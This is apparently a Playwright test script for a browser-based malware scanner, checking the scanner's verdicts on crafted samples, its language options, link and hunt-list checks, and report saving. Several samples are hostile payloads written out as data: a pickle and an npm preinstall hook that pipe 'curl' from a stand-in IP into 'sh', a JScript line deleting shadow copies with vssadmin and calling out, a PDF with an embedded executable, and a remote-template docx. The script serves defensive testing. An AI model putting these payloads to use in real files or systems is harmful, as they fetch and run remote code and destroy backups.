"""Opens the built page in a real browser at phone size and scans harmless files. Not collected by pytest.
usage: python tests/browser_check.py chromium|firefox|webkit [web|offline ...]      (needs playwright, and site/ from tools/build_site.sh)"""
import base64, http.server, io, subprocess, sys, tempfile, threading, time, zipfile
from pathlib import Path
from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parent.parent
SITE = ROOT / "site"
bad = []


def ck(name, ok, seen=""):
    print("ok  " if ok else "FAIL", name, str(seen).replace("\n", " | ")[:260], flush=True)
    if not ok: bad.append(name)


def samples():
    d = Path(tempfile.mkdtemp())
    exe = d / "threat.exe"
    subprocess.run(["x86_64-w64-mingw32-gcc", "-O1", "-w", str(ROOT / "tests/samples/threat_sim.c"), "-o", str(exe), "-lws2_32", "-lcrypt32", "-ladvapi32", "-lwininet", "-luser32", "-lshell32"], check=True)
    (d / "ok.c").write_text('#include <stdio.h>\nint main(int c,char**v){int s=0;for(int i=0;i<c*50;i++)s+=i;printf("hello %d\\n",s);return 0;}')
    subprocess.run(["x86_64-w64-mingw32-gcc", "-O1", str(d / "ok.c"), "-o", str(d / "ok.exe")], check=True)
    z = io.BytesIO()
    with zipfile.ZipFile(z, "w", zipfile.ZIP_DEFLATED) as f: f.writestr("inside/note.txt", "hello"); f.write(exe, "inside/setup.exe")
    seven = d / "a.7z"
    subprocess.run(["7z", "a", "-bso0", "-bsp0", str(seven), str(exe)], check=True)
    js = b"var s=new ActiveXObject('WScript.Shell');s.Run('vssadmin delete shadows /all /quiet');var x=new ActiveXObject('MSXML2.XMLHTTP');x.open('GET','http://203.0.113.9:8081/a',false);x.send();"
    page = b"<!doctype html><html><head><title>Bakery</title></head><body><h1>Fresh bread</h1><script>document.title='Bakery open';</script></body></html>"
    sys.path.insert(0, str(ROOT / "tests"))
    from test_hide import BAD, png, zipped
    trick, odd = png(b"\n" + BAD + b"<!--"), png(b"\n<html><h1>A game</h1></html><!--") + zipped({"readme.txt": b"hello"})
    from test_papers import pdf, stream, pack, OPEN, REL
    import zlib
    hid = pdf(b"/Names<</EmbeddedFiles<</Names[(a)5 0 R]>>>>", b"<</Type/Filespec/F(invoice.exe)/EF<</F 6 0 R>>>>", stream(zlib.compress(exe.read_bytes()), b"/FlateDecode", b"/Type/EmbeddedFile"))
    papers = {"invoice.pdf": (hid, "Unsafe"), "notes.pdf": (pdf(), "not"), "letter.docx": (pack({"word/document.xml": "<w:document>Hello</w:document>"}), "not"),
              "model.pkl": (b"cposix\nsystem\n(S'curl -s http://203.0.113.9/a | sh'\ntR.", "Unsafe"), "package.json": (b'{"scripts": {"preinstall": "curl -s http://203.0.113.9/a | sh"}}', "Unsafe"), "ok-package.json": (b'{"scripts": {"test": "jest"}}', "not"),
              "order.docx": (pack({"word/document.xml": "<w:document/>", "word/_rels/settings.xml.rels": REL % ("attachedTemplate", "http://203.0.113.9/a.dotm")}), "Unsafe"),
              "form.rtf": (b"{\\rtf1{\\object\\objupdate{\\*\\objdata 0105000002000000080000005061636b616765000000000000000000" + b"%08x" % 0 + exe.read_bytes()[:60_000].hex().encode() + b"}}}", "Unsafe")}
    return {**papers, "picture-page.png": (trick, "Unsafe"), "picture-game.png": (odd, "Be careful"), "eicar.txt": (b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", None), "threat.exe": (exe.read_bytes(), "Unsafe"), "ok.exe": ((d / "ok.exe").read_bytes(), "not"), "spread.js": (js, "Unsafe"),
            "page.html": (page, "not"), "pack.zip": (z.getvalue(), "Unsafe"), "pack.7z": (seven.read_bytes(), "Unsafe")}


GIVE = """([name, b64]) => { const b = Uint8Array.from(atob(b64), c => c.charCodeAt(0)), t = new DataTransfer(); t.items.add(new File([b], name));
  const i = document.getElementById('pick'); i.files = t.files; i.dispatchEvent(new Event('change', { bubbles: true })); }"""
IDLE = "() => /Ready|Done/.test(document.getElementById('status').textContent) && document.getElementById('cancel').hidden"


def run(pw, engine, mode, files):
    print(f"--- {engine}, {mode}", flush=True)
    b = getattr(pw, engine).launch()
    page = b.new_page(viewport={"width": 390, "height": 844}, accept_downloads=True)
    page.on("pageerror", lambda e: ck("page error", False, e))
    page.on("console", lambda m: m.type == "error" and print("     console:", m.text[:300], flush=True))
    t = lambda q: page.inner_text(q) if page.locator(q).count() else ""
    s = time.time()
    page.goto((SITE / "malpeel-offline.html").as_uri() if mode == "offline" else f"http://localhost:{PORT}/")
    try: page.wait_for_function(IDLE, timeout=150_000)
    except Exception: pass
    ck("loads", page.evaluate(IDLE), f"{time.time() - s:.0f}s {t('#status')}")
    if bad and bad[-1] == "loads": return b.close()
    try: page.wait_for_function("() => document.getElementById('rules').textContent.length > 5", timeout=60_000)
    except Exception: pass
    ck("rules loaded", "expert detection rules are loaded" in t("#rules"), t("#rules"))
    ck("threat list loaded", "known malware fingerprints" in t("#db"), t("#db")[:90])
    for name, (data, want) in files.items():
        page.wait_for_timeout(500)
        page.evaluate("() => { document.getElementById('tldrbody').textContent = '' }")
        s = time.time()
        page.evaluate(GIVE, [name, base64.b64encode(data).decode()])
        try:
            page.wait_for_function("() => document.getElementById('tldrbody').textContent.length > 5", timeout=420_000)
            page.wait_for_function(IDLE, timeout=240_000)
        except Exception: pass
        top = t("#tldr")
        ck(f"{name} verdict", bool(top) and (("Unsafe" in top) if want == "Unsafe" else (want in top) if want == "Be careful" else ("Unsafe" not in top) if want else True), f"{time.time() - s:.0f}s {top[:110]}")
        ck(f"{name} engines ran", bool(t("#enginelist")) and "could not" not in t("#enginelist").lower() and "failed" not in t("#enginelist").lower(), t("#enginescore"))
        if name == "threat.exe":
            for w in ("YARA-X", "Program VM"): ck(f"{w} listed", w in t("#enginelist"))
            ck("VM saw the server", "4444" in t("#tldr"), t("#tldr .glance")[:200])
            ck("lab report has 20 blocks", page.locator("#labblocks > section").count() == 20)
            ck("fits a phone", page.evaluate("() => document.documentElement.scrollWidth <= 391"), page.evaluate("() => document.documentElement.scrollWidth"))
            for lang, w in (("es", "No identificado"), ("fr", "Non identifi\u00e9"), ("en", "Not Identified")):
                page.select_option("#langpick", lang)
                ck(f"language {lang}", w in t("#labblocks"))
            with page.expect_download() as d: page.click("#save")
            ck("report saves", "## Lab report" in Path(d.value.path()).read_text(encoding="utf-8"))
        if name == "invoice.pdf":
            ck("VM ran the program hidden in the PDF", "4444" in t("#tldr"), t("#tldr .glance")[:200])
            try: page.wait_for_function("() => /Ghidra/.test(document.getElementById('enginelist').textContent)", timeout=5000)
            except Exception: pass
            ck("code check read the program hidden in the PDF", "Ghidra" in t("#enginelist"), t("#enginelist").partition("Ghidra")[2][:200])
        if name == "spread.js": ck("script VM saw the server", "8081" in t("#tldr"))
    page.fill("#link", "https://paypa1-login.example.com/verify")
    page.click("#linkform button")
    page.wait_for_timeout(1500)
    ck("link check", "really belongs to example.com" in t("#linkout"), t("#linkout")[:120])
    page.evaluate("() => { const h = document.getElementById('huntbox'); h.open = true; }")
    page.fill("#huntlist", "bad[.]example\nnothere.example\n# a note")
    page.click("#huntform button")
    ck("hunt list set", "2" in t("#huntsays"), t("#huntsays"))
    page.evaluate("() => { document.getElementById('tldrbody').textContent = '' }")
    page.evaluate(GIVE, ["notes.txt", base64.b64encode(b"see http://bad.example/x and\nDB_PASSWORD=correct-horse-battery").decode()])
    try: page.wait_for_function("() => document.getElementById('tldrbody').textContent.length > 5", timeout=240_000); page.wait_for_function(IDLE, timeout=240_000)
    except Exception: pass
    ck("hunt finds it", "bad.example" in t("#tldr"), t("#tldr")[:300])
    ck("private data warning, without the value", "Password in a setting" in t("#tldr") and "correct-horse" not in t("#tldr"))
    page.goto(page.url.split("#")[0] + "#malware-ransomware")
    page.wait_for_timeout(600)
    ck("malware page", page.is_visible("#malwarebody") and "Turn it off only if" in t("#malware-ransomware"))
    ck("says when to reinstall", "reinstall the operating system" in t("#malware-ransomware") and page.locator("#malwarebody .reinstall").count() == 17)
    page.click("#malware-ransomware .reinstall a")
    page.wait_for_timeout(400)
    ck("reinstall steps open", "Media Creation Tool" in t("#malware-reinstall"))
    if len(sys.argv) > 9: page.screenshot(path=sys.argv[9])
    if mode == "web":                         # a scanner that goes silent must be replaced, and the file still scanned
        page = b.new_page(viewport={"width": 390, "height": 844})
        page.add_init_script("""globalThis.MALPEEL_TEST_SILENT = 90000; let n = 0; const W = Worker;
          globalThis.Worker = class extends W { constructor(...a) { super(...a); this.first = !n++; } postMessage(m, ...r) { if (this.first && m && m.file) return; super.postMessage(m, ...r); } };""")
        page.goto(f"http://localhost:{PORT}/")
        try: page.wait_for_function(IDLE, timeout=150_000)
        except Exception: pass
        page.evaluate(GIVE, ["page.html", base64.b64encode(files["page.html"][0]).decode()])
        try: page.wait_for_function("() => document.getElementById('tldrbody').textContent.length > 5", timeout=240_000)
        except Exception: pass
        ck("a silent scanner is replaced", "Looks clean" in page.inner_text("#tldr"), page.inner_text("#status"))
    b.close()


if __name__ == "__main__":
    class Quiet(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a): pass
    h = http.server.ThreadingHTTPServer(("127.0.0.1", 0), lambda *a: Quiet(*a, directory=str(SITE)))
    PORT = h.server_address[1]
    threading.Thread(target=h.serve_forever, daemon=True).start()
    with sync_playwright() as pw:
        files = samples()
        for m in sys.argv[2:] or ["web", "offline"]:
            try: run(pw, sys.argv[1], m, files)
            except Exception as e: ck(f"{m} finished", False, repr(e)[:400])
    print("FAILED: " + ", ".join(bad) if bad else "all good")
    sys.exit(bool(bad))
